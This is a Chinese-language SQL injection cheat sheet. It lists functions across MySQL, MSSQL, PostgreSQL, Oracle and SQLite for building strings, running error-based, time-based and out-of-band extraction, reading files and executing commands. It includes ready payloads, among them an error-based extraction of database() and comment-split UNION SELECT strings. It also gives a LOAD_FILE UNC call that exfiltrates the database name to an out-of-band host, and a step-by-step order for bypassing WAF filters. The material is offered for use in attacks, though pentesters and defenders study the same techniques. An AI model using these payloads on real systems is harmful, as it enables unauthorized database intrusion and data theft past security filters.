# 冷门函数

> 可用性取决于 DBMS 版本与权限。先发 `SELECT <fn>(无害参数)` 确认可用，再替换进 payload；一次只换一个函数。

## MySQL

| 用途 | 函数 | 示例 |
| --- | --- | --- |
| 字符串构造 | `CHAR()` `UNHEX()` `FROM_BASE64()` `CONVERT(0x.. USING utf8mb4)` | `CHAR(97,100,109,105,110)` = `admin` |
| 截取/拼接 | `MID()` `LEFT()` `RIGHT()` `SUBSTRING_INDEX()` `INSERT()` `REPLACE()` `LPAD()` `REVERSE()` | `MID((SELECT database()),1,1)` |
| 选择/索引 | `ELT()` `FIELD()` `MAKE_SET()` `EXPORT_SET()` `FIND_IN_SET()` | `ELT(1,'a','b')` |
| 比较 | `STRCMP()` `LOCATE()` `INSTR()` `LIKE` `BETWEEN` `REGEXP` | `STRCMP(user(),'root')=0` |
| 时间 | `BENCHMARK()` `GET_LOCK()` `MASTER_POS_WAIT()` | `BENCHMARK(1000000,MD5('a'))` |
| 报错 | `GTID_SUBSET()` `GTID_SUBTRACT()` `NAME_CONST()` `UPDATEXML()` `EXTRACTVALUE()` | `GTID_SUBSET(CONCAT(0x7e,(SELECT database())),1)` |
| 元数据 | `mysql.innodb_table_stats` `mysql.innodb_index_stats` `sys.schema_table_statistics` | `information_schema` 被拦时换表 |
| 带外 | `LOAD_FILE()` + UNC | `LOAD_FILE(CONCAT('\\\\',(SELECT database()),'.OAST\\a'))` |

```sql
/* 无引号、无 SUBSTR */
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
AND (SELECT 1 FROM (SELECT NAME_CONST(version(),1),NAME_CONST(version(),1))x)

/* 无空格 */
UN/**/ION/**/SEL/**/ECT/**/1,2,3
/*!50000UNION*//*!50000SELECT*/1,2,3
```

## MSSQL

| 用途 | 函数 |
| --- | --- |
| 拆分 | `PARSENAME('a.b.c',1)` |
| 构造 | `CHAR()` `NCHAR()` `CONCAT_WS()` `STUFF()` `REPLICATE()` `TRANSLATE()` |
| 行集 | `STRING_SPLIT()` `OPENJSON()` |
| 报错 | `CONVERT(int,(SELECT ...))` `RAISERROR()` `FORMATMESSAGE()` |
| 时间 | `WAITFOR DELAY '0:0:3'` |
| 带外 | `xp_dirtree` `xp_fileexist` `OPENROWSET` |
| 元数据 | `sys.objects` `sys.columns` `DB_ID()` `OBJECT_ID()` `COL_LENGTH()` `COL_NAME()` |
| 环境 | `SERVERPROPERTY()` `CONNECTIONPROPERTY()` `SUSER_SNAME()` |

## PostgreSQL

| 用途 | 函数 |
| --- | --- |
| 构造 | `CHR()` `||` `CONCAT()` `REPEAT()` `REVERSE()` `DECODE('61646d696e','hex')` `TO_HEX()` |
| 拆分 | `SPLIT_PART()` `STRING_TO_ARRAY()` + `UNNEST()` `REGEXP_MATCHES()` |
| 整表 | `QUERY_TO_XML()` `TABLE_TO_XML()` |
| 时间 | `PG_SLEEP()` `PG_SLEEP_FOR()` |
| 文件/命令 | `PG_READ_FILE()` `PG_LS_DIR()` `LO_IMPORT()` `COPY ... TO PROGRAM` |
| 元数据 | `pg_class` `pg_attribute` `pg_proc` `CURRENT_SETTING()` |

## Oracle

| 用途 | 函数 |
| --- | --- |
| 构造/截取 | `CHR()` `NCHR()` `||` `REPLACE()` `TRANSLATE()` `SUBSTRB()` `LENGTHB()` |
| 内部表示 | `DUMP(expr,1016)` `VSIZE()` |
| 报错 | `UTL_INADDR.GET_HOST_ADDRESS()` `CTXSYS.DRITHSX.SN()` `XMLTYPE` |
| 时间 | `DBMS_PIPE.RECEIVE_MESSAGE('a',3)` `DBMS_LOCK.SLEEP(3)` `DBMS_SESSION.SLEEP(3)` |
| 带外 | `UTL_HTTP.REQUEST()` `HTTPURITYPE().GETCLOB()` `DBMS_LDAP.INIT()` |
| 元数据 | `ALL_TABLES` `ALL_TAB_COLUMNS` `V$VERSION` `SYS_CONTEXT()` |
| 编码/哈希 | `RAWTOHEX()` `HEXTORAW()` `STANDARD_HASH()` `UTL_RAW.CAST_TO_VARCHAR2()` |

## SQLite

| 用途 | 函数 |
| --- | --- |
| 构造 | `CHAR()` `PRINTF('%c',65)` `HEX()` `UNHEX()` `QUOTE()` `||` |
| 探测 | `TYPEOF()` `SQLITE_VERSION()` `SQLITE_SOURCE_ID()` |
| JSON | `JSON_EXTRACT()` `JSON_TYPE()` `JSON_VALID()` |
| 时间 | 递归 CTE、`RANDOMBLOB(100000000)`、`ZEROBLOB()` |
| 元数据 | `sqlite_master` `PRAGMA table_info()` |

## 替换顺序

1. 引号被拦 → `0x..` / `CHAR()` / `UNHEX()` / `FROM_BASE64()`。
2. 空格被拦 → `/**/` / `%09` / `%0a` / 括号。
3. `SUBSTR` 被拦 → `MID` / `LEFT` / `SUBSTRING_INDEX`。
4. `SLEEP` 被拦 → `BENCHMARK` / `GET_LOCK` / 重查询；MSSQL 用 `WAITFOR`。
5. `UNION` 被拦 → 报错注入 / 布尔 / 时间 / 带外。
6. `information_schema` 被拦 → 系统表（见上）。
7. 函数名被拦 → 注释拆词 / 大小写 / 版本注释 `/*!50000*/`。

每换一次只改一个变量，记录 WAF 的拦截特征（状态码、响应头、body 关键字）。
